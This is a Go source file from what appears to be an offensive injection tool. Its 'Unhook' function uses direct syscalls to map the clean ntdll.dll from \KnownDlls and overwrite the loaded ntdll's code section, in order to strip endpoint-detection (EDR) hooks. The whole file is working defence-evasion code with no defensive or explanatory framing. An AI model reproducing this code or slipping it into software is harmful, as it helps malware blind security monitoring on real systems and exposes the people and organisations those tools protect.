//go:build windows

package evasion

import (
	"go-inject/internal/winsys"
	"syscall"
	"unsafe"
)

type ntUnicodeString struct {
	Length        uint16
	MaximumLength uint16
	_             [4]byte
	Buffer        uintptr
}

type ntObjectAttributes struct {
	Length                   uint32
	_                        [4]byte
	RootDirectory            uintptr
	ObjectName               uintptr
	Attributes               uint32
	_                        [4]byte
	SecurityDescriptor       uintptr
	SecurityQualityOfService uintptr
}

// Unhook restores ntdll.dll's .text section from the \KnownDlls clean copy,
// removing EDR userland hooks. All NT calls use direct syscalls so hooked
// stubs are never invoked during the unhook process itself.
func Unhook() {
	nameW, err := syscall.UTF16FromString("\\KnownDlls\\ntdll.dll")
	if err != nil {
		return
	}
	var ustr ntUnicodeString
	ustr.Length = uint16(len(nameW)*2 - 2)
	ustr.MaximumLength = ustr.Length + 2
	ustr.Buffer = uintptr(unsafe.Pointer(&nameW[0]))

	var objAttrs ntObjectAttributes
	objAttrs.Length = uint32(unsafe.Sizeof(objAttrs))
	objAttrs.ObjectName = uintptr(unsafe.Pointer(&ustr))
	objAttrs.Attributes = 0x40 // OBJ_CASE_INSENSITIVE

	var secHandle uintptr
	status := winsys.DoSyscall(winsys.SSNNtOpenSection,
		uintptr(unsafe.Pointer(&secHandle)),
		0x05, // SECTION_MAP_READ | SECTION_QUERY
		uintptr(unsafe.Pointer(&objAttrs)),
		0, 0, 0, 0, 0, 0, 0, 0)
	if status != 0 || secHandle == 0 {
		return
	}
	defer winsys.DoSyscall(winsys.SSNNtClose, secHandle, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)

	var cleanBase, viewSize uintptr
	status = winsys.DoSyscall(winsys.SSNNtMapViewOfSection,
		secHandle,
		^uintptr(0),
		uintptr(unsafe.Pointer(&cleanBase)),
		0, 0, 0,
		uintptr(unsafe.Pointer(&viewSize)),
		2,    // ViewUnmap
		0,
		0x02, // PAGE_READONLY
		0)
	if status != 0 || cleanBase == 0 {
		return
	}
	defer winsys.DoSyscall(winsys.SSNNtUnmapViewOfSection,
		^uintptr(0), cleanBase, 0, 0, 0, 0, 0, 0, 0, 0, 0)

	ntdllW, _ := syscall.UTF16PtrFromString("ntdll.dll")
	ntdllBase, _, _ := procGetModHandle.Call(uintptr(unsafe.Pointer(ntdllW)))
	if ntdllBase == 0 {
		return
	}

	ntOff  := *(*uint32)(unsafe.Pointer(cleanBase + 0x3C))
	numSec := *(*uint16)(unsafe.Pointer(cleanBase + uintptr(ntOff) + 0x06))
	optSz  := *(*uint16)(unsafe.Pointer(cleanBase + uintptr(ntOff) + 0x14))
	secTbl := cleanBase + uintptr(ntOff) + 0x18 + uintptr(optSz)

	for i := uint16(0); i < numSec; i++ {
		off  := secTbl + uintptr(i)*40
		name := *(*[8]byte)(unsafe.Pointer(off))
		if name[0] != '.' || name[1] != 't' || name[2] != 'e' || name[3] != 'x' || name[4] != 't' {
			continue
		}
		vSize  := *(*uint32)(unsafe.Pointer(off + 8))
		vAddr  := *(*uint32)(unsafe.Pointer(off + 12))
		rawPtr := *(*uint32)(unsafe.Pointer(off + 20))
		if vSize == 0 || rawPtr == 0 {
			break
		}
		src := cleanBase + uintptr(rawPtr)
		dst := ntdllBase + uintptr(vAddr)
		sz  := uintptr(vSize)

		var old uint32
		base := dst
		winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
			^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
			0x40, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)

		for j := uintptr(0); j < sz; j++ {
			*(*byte)(unsafe.Pointer(dst + j)) = *(*byte)(unsafe.Pointer(src + j))
		}

		winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
			^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
			uintptr(old), uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
		break
	}
}
